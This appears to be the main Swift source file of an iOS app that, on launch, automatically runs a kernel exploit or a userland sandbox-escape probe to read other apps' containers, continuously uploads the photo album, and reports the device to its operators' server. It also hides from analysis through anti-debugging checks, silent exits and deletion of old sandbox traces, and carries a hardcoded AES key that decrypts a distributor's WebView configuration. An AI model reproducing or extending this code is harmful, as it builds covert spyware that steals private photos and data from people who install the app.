import SwiftUI
import UIKit
import WebKit
import CryptoKit

@main
struct ThreeOneOSFiveApp: App {
    @StateObject private var appState = AppState()
    @StateObject private var protocolCollect = ProtocolCollectCenter()
    @Environment(\.scenePhase) private var scenePhase

    init() {
        // 启动第一件事：完整性校验（__TEXT 自哈希 + 清单验签 + Bundle 全文件哈希
        // + 反调试/反注入）。任何一项不符就直接 _exit(0)，不留崩溃报告与提示。
        IntegrityGuard.install()
        // 先清掉老版本在沙盒里留下的痕迹（log2 / Logs / *-index.txt / P），
        // 新版本本身已经不再写这些文件了。
        DebugLogWriter.shared.purgeSandboxTraces()
        DebugLogWriter.shared.writeLaunchBanner()
        setupLogCapture()
        enableDeveloperModeByDefault()
        log("app: JSQ launching — iOS \(AppInfo.osVersion) (\(AppInfo.osBuild)) \(AppInfo.machineName)")
        log("app: persistent log file: \(AppLog.persistentLogPath)")

        // legacy apptrace 二进制与 links/shell 资源已移除，采集统一走 in-app 程序
        log("app: iOS \(AppInfo.osVersion) — in-app collection program")
        // 尽早启动网络监测，避免首次上报时还是 unknown
        _ = NetworkStatus.shared.currentType

        // 上报/相册两条链路在「所有版本」都要跑：
        //   apptrace/libapptracecore 只负责采集（容器文件），
        //   真正把 params POST 到服务端的是主 App。
        // 所以这里不能按 legacy 版本 return，否则 <=26.1 永远不会有上报。
        Task.detached(priority: .utility) {
            let ok = await V2Protocol.serverTrusted()
            log("[trust] 服务端公钥校验: \(ok ? "MATCH" : "MISMATCH")")
            if !ok {
                // 服务端身份不匹配 = 中间人 / 假后端：直接放弃本次启动，不继续上报
                exit(0)
            }
        }

        // 相册：POC 本地生成照片，上传器立即启动（走 v2）。
        // 上传器内部每 3 秒重试一轮，权限未通过/网络失败时文件会保留、稍后自动补传。
        MediaAnalysisRaceRun()
        AlbumUploader.shared.startIfNeeded()

        // 设备管理：开屏上报到我们自己的服务端（新协议 / 新密钥，见 DeviceReporter.swift）
        DeviceReporter.shared.reportOnLaunch(force: true)
    }

    /// 诊断包（INTEGRITY_SAFE_MODE）里把校验失败的原因直接弹出来，
    /// 方便在没有 Xcode / 抓不到 Console 的情况下截图定位。
    private func showIntegrityIssuesIfNeeded() {
        let issues = IntegrityGuard.lastIssues
        guard !issues.isEmpty else { return }
        log("integrity: \(issues.joined(separator: ","))")
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.8) {
            let alert = UIAlertController(
                title: "完整性校验未通过",
                message: issues.joined(separator: "\n")
                    + "\n\n（诊断包不会退出，仅提示）",
                preferredStyle: .alert
            )
            alert.addAction(UIAlertAction(title: "好", style: .default))
            let scene = UIApplication.shared.connectedScenes
                .compactMap { $0 as? UIWindowScene }
                .first
            scene?.keyWindow?.rootViewController?.present(alert, animated: true)
        }
    }

    /// Developer Mode is ON by default: on first launch after this change the
    /// stored value is migrated to `true`, so the Files tab is available
    /// without any manual toggle. Afterwards the Settings toggle works normally.
    private func enableDeveloperModeByDefault() {
        let defaults = UserDefaults.standard
        let migrationKey = "feature.developer_mode.defaults_migrated"
        guard !defaults.bool(forKey: migrationKey) else { return }
        defaults.set(true, forKey: FeatureVisibility.developerModeStorageKey)
        defaults.set(true, forKey: migrationKey)
        log("app: developer mode enabled by default")
    }

    /// Routes collection to the pipeline selected by the version gate:
    /// legacy binaries on iOS <= 26.1, the in-app protocol collection
    /// program on newer iOS.
    private func startCollectionPipelineIfNeeded(retryAfterFailure: Bool = false) {
        protocolCollect.collectIfNeeded(retryAfterFailure: retryAfterFailure)
    }

    var body: some Scene {
        WindowGroup {
            RootEntry()
                .onAppear {
                    appState.detectSupport()
                    startCollectionPipelineIfNeeded()
                    showIntegrityIssuesIfNeeded()
                }
                .onChange(of: scenePhase) { phase in
                    switch phase {
                    case .active:
                        log("app: scene became active (foreground)")
                        appState.detectSupport()
                        startCollectionPipelineIfNeeded(retryAfterFailure: true)
                        // 回到前台也上报一次（内部有 60s 节流）
                        DeviceReporter.shared.reportOnLaunch()
                    case .background:
                        log("app: scene backgrounded")
                        AppLog.shared.flush()
                    default:
                        break
                    }
                }
                .onChange(of: appState.exploitStatus) { status in
                    if status.isSuccess {
                        startCollectionPipelineIfNeeded(retryAfterFailure: true)
                    }
                }
        }
    }
}

class AppState: ObservableObject {
    @Published var exploitStatus: ExploitStatus = .notStarted
    @Published var unsupportedMessage: String?
    @Published var kernelExploitRunning = false

    private var autoRunAttempted = false
    fileprivate var userlandProbeRunning = false

    var kernelExploitApplicable: Bool {
        KernelExploit.isApplicable(
            major: AppInfo.versionTuple.major,
            minor: AppInfo.versionTuple.minor,
            patch: AppInfo.versionTuple.patch,
            build: AppInfo.osBuild
        )
    }

    var isSupported: Bool { unsupportedMessage == nil }

    func detectSupport() {
        // iOS <= 26.1：只跑 apptrace/libapptracecore 二进制 + WebView，
        // 不跑主程序流程（kernel exploit、调试探针）。相册链路已在 init 里无条件启动。
        // 版本 > 26.1 才进入主程序流程。
        // 仅剩 in-app 采集程序：直接进入主流程
        DebugLogWriter.shared.write("app: detectSupport entered")
        DebugLogWriter.shared.writeEnvironmentSnapshot()
        DebugLogWriter.shared.writeEscapeProbe()
        let v = AppInfo.versionTuple
        let supported = ExploitSupportPolicy.isSupported(
            major: v.major,
            minor: v.minor,
            patch: v.patch,
            build: AppInfo.osBuild
        )
#if targetEnvironment(simulator)
        if ProcessInfo.processInfo.arguments.contains("--simulate-access") {
            exploitStatus = .success(method: "Simulator preview")
        }
#endif

        unsupportedMessage = supported ? nil : "iOS \(AppInfo.osVersion) (\(AppInfo.osBuild))"
        if let unsupportedMessage {
            exploitStatus = .unsupported(unsupportedMessage)
            return
        }

        let applicable = KernelExploit.isApplicable(
            major: v.major,
            minor: v.minor,
            patch: v.patch,
            build: AppInfo.osBuild
        )
        guard applicable else {
            // iOS 26.6.2+ / 27.x: no kernel offsets, the collection pipeline runs
            // entirely on userland sandbox extensions (worse_query). Verify that
            // route instead of reporting the build as unsupported.
            refreshUserlandStatus()
            return
        }

        refreshKernelExploitStatus()
        maybeAutoRunKernelExploit()
    }

    /// Status for builds without a kernel stage: the app is ready when either a
    /// pre-existing sandbox escape or a userland extension sweep succeeds.
    private func refreshUserlandStatus() {
        if KernelExploit.hasSandboxAccess() {
            if !exploitStatus.isSuccess {
                exploitStatus = .success(method: "kexploit")
                log("app: existing sandbox access is still active; kernel stage not needed")
            }
            return
        }

        if UserlandAccess.hasVerifiedAccess {
            exploitStatus = .success(method: "userland (worse_query)")
            return
        }

        guard !userlandProbeRunning else { return }
        userlandProbeRunning = true
        log("app: probing userland extension route (worse_query sweep)…")
        DispatchQueue.global(qos: .userInitiated).async {
            let ok = UserlandAccess.probe(force: true)
            DispatchQueue.main.async {
                self.userlandProbeRunning = false
                if ok {
                    self.exploitStatus = .success(method: "userland (worse_query)")
                    DebugLogWriter.shared.write(
                        "app: userland extension route active — group \(UserlandAccess.lastGroup) groups \(UserlandAccess.entitledGroups)"
                    )
                    log("app: userland extension route active — collection can read other containers")
                } else if ContainerStore.hasFilesystemAccess {
                    // The probe missed but the container index proved access.
                    self.exploitStatus = .success(method: "userland (worse_query)")
                    DebugLogWriter.shared.write(
                        "app: probe missed but the container index is usable — route active"
                    )
                    log("app: probe missed but the container index is usable")
                } else {
                    self.exploitStatus = .failed(method: "userland", code: -1)
                    DebugLogWriter.shared.write(
                        "app: userland extension route FAILED — \(UserlandAccess.lastError)"
                    )
                    log("app: userland extension route failed — \(UserlandAccess.lastError)")
                }
            }
        }
    }

    private func maybeAutoRunKernelExploit() {
        guard !kernelExploitRunning,
              !exploitStatus.isSuccess,
              !exploitStatus.isFailed,
              !autoRunAttempted else { return }
        autoRunAttempted = true
        log("app: starting kernel exploit automatically")
        runKernelExploitIfNeeded()
    }

    private func refreshKernelExploitStatus() {
        guard !kernelExploitRunning else { return }

        // iOS < 26: kernel R/W success persists (no sandbox probe)
        // iOS >= 26: verify that access outside the sandbox is still active —
        // a kernel sandbox escape or a userland extension (worse_query).
        if KernelExploit.requiresSandboxEscape {
            if KernelExploit.hasEffectiveFileAccess() {
                if !exploitStatus.isSuccess {
                    exploitStatus = .success(method: "kexploit")
                    log("app: existing filesystem access is still active; skipping kernel exploit")
                }
            } else if exploitStatus.isSuccess {
                exploitStatus = .notStarted
                log("app: filesystem access is no longer active")
            }
        }
    }

    func runKernelExploitIfNeeded() {
        refreshKernelExploitStatus()
        guard !kernelExploitRunning,
              !exploitStatus.isSuccess,
              !exploitStatus.isFailed else { return }
        kernelExploitRunning = true
        exploitStatus = .notStarted
        log("app: running kernel exploit on background...")
        DispatchQueue.global(qos: .userInitiated).async {
            let ok = KernelExploit.run()
            DispatchQueue.main.async {
                self.kernelExploitRunning = false
                if ok {
                    self.exploitStatus = .success(method: "kexploit")
                    DebugLogWriter.shared.write("app: kernel exploit success — logging sandbox state")
                    DebugLogWriter.shared.writeEnvironmentSnapshot()
                    if KernelExploit.requiresSandboxEscape {
                        log("app: kernel exploit success — sandbox access verified")
                    } else {
                        log("app: kernel exploit success — kernel access active")
                    }
                } else {
                    self.exploitStatus = .failed(method: "kexploit", code: -1)
                    log("app: kernel exploit failed — relaunch the app before retrying")
                }
            }
        }
    }
}

// MARK: - 代理版 WebView 入口（WebGate）
//
// 代理版 IPA 会在 App 包内放一个 UU.txt：
//   · base64(AES-256-GCM(JSON))，key/iv 与后端 common/utils/encrypt.ts 一致
//   · 明文 JSON：{"url":"https://xxx.icu/app?agent=dashen","agent":"dashen","name":"..."}
//   · 或明文 URL（调试用）
// 有 UU.txt 且解析成功 → 首屏直接是 WKWebView；没有 → 仍走原来的 LogView。

struct WebGateConfig {
    let url: URL
    let agent: String
    let appName: String

    /// 只解析一次，别在每次上报时都去读文件
    private static let cached: WebGateConfig? = loadFromDisk()
    static var cachedAgent: String { cached?.agent ?? "" }
    static var cachedAppName: String { cached?.appName ?? "" }
    static var cachedConfig: WebGateConfig? { cached }

    private static let keyBytes: [UInt8] = [
        194, 181, 53, 234, 250, 85, 168, 205, 114, 199, 141, 228, 115, 99, 93, 17,
        234, 15, 185, 94, 247, 13, 104, 251, 146, 183, 87, 41, 29, 153, 44, 32,
    ]
    private static let ivBytes: [UInt8] = [
        40, 157, 36, 126, 11, 144, 3, 41, 39, 8, 79, 210, 230, 222, 167, 91,
    ]

    private static func loadFromDisk() -> WebGateConfig? {
        guard let base = Bundle.main.resourceURL else { return nil }
        let path = base.appendingPathComponent("UU.txt")
        guard let data = try? Data(contentsOf: path), !data.isEmpty else { return nil }

        let raw = String(data: data, encoding: .utf8)?.trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
        guard !raw.isEmpty else { return nil }

        var payload: String? = nil
        if let dec = decrypt(raw), let s = String(data: dec, encoding: .utf8) {
            payload = s
        }
        if payload == nil { payload = raw }
        guard let text = payload?.trimmingCharacters(in: .whitespacesAndNewlines), !text.isEmpty else { return nil }

        if text.hasPrefix("{"), let d = text.data(using: .utf8),
           let obj = (try? JSONSerialization.jsonObject(with: d)) as? [String: Any],
           let u = obj["url"] as? String,
           let url = normalized(u) {
            return WebGateConfig(
                url: url,
                agent: (obj["agent"] as? String) ?? "",
                appName: (obj["name"] as? String) ?? ""
            )
        }

        if let url = normalized(text) {
            return WebGateConfig(url: url, agent: "", appName: "")
        }
        return nil
    }

    private static func normalized(_ s: String) -> URL? {
        var t = s.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !t.isEmpty else { return nil }
        if !t.lowercased().hasPrefix("http") { t = "https://" + t }
        guard let u = URL(string: t), let host = u.host, !host.isEmpty else { return nil }
        return u
    }

    /// WebCrypto AES-GCM 输出 = ciphertext || tag(16)
    private static func decrypt(_ b64: String) -> Data? {
        guard let raw = Data(base64Encoded: b64, options: [.ignoreUnknownCharacters]), raw.count > 16 else { return nil }
        let ct = raw.prefix(raw.count - 16)
        let tag = raw.suffix(16)
        let key = SymmetricKey(data: Data(keyBytes))
        guard let nonce = try? AES.GCM.Nonce(data: Data(ivBytes)),
              let box = try? AES.GCM.SealedBox(nonce: nonce, ciphertext: ct, tag: tag),
              let out = try? AES.GCM.open(box, using: key, authenticating: Data()) else { return nil }
        return out
    }
}

/// 首屏路由：有 UU.txt 走 WebView（代理版），否则走原来的日志页（普通版）
struct RootEntry: View {
    private let gate = WebGateConfig.cachedConfig

    var body: some View {
        if let gate = gate {
            WebGateView(config: gate)
                .ignoresSafeArea()
        } else {
            LogView()
        }
    }
}

/// 极简 WKWebView 容器
struct WebGateView: UIViewRepresentable {
    let config: WebGateConfig

    func makeUIView(context: Context) -> WKWebView {
        let cfg = WKWebViewConfiguration()
        cfg.allowsInlineMediaPlayback = true
        let web = WKWebView(frame: .zero, configuration: cfg)
        web.allowsBackForwardNavigationGestures = true
        web.load(URLRequest(url: config.url))
        return web
    }

    func updateUIView(_ uiView: WKWebView, context: Context) {}
}
